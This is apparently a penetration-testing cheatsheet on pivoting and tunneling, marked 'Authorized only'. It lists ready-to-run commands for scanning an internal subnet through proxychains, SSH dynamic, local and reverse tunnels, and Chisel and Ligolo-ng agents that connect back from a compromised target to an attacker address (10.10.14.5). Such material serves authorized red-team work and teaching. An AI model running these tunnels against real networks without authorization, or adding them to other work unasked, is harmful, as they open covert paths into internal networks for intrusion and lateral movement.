# Cheatsheet — Pivoting & Tunneling. Authorized only.
```bash
export LHOST=10.10.14.5
```
## proxychains (route tools through a compromised host)
```bash
# /etc/proxychains4.conf -> socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 10.0.0.0/24
```
## SSH tunnels
```bash
ssh -D 1080 user@pivot                 # dynamic SOCKS proxy
ssh -L 8080:127.0.0.1:80 user@pivot    # local forward (reach internal :80)
ssh -R 1080 user@attacker              # reverse, when target can't reach you inbound
```
## Chisel (no SSH on target)
```bash
# attacker:
./chisel server -p 8000 --reverse
# target:
./chisel client $LHOST:8000 R:1080:socks
```
## Ligolo-ng (modern, clean)
```bash
# attacker: ./proxy -selfcert ; add route to the internal subnet
# target:   ./agent -connect $LHOST:11601 -ignore-cert
```
**Next:** `hopeup sheet reporting`
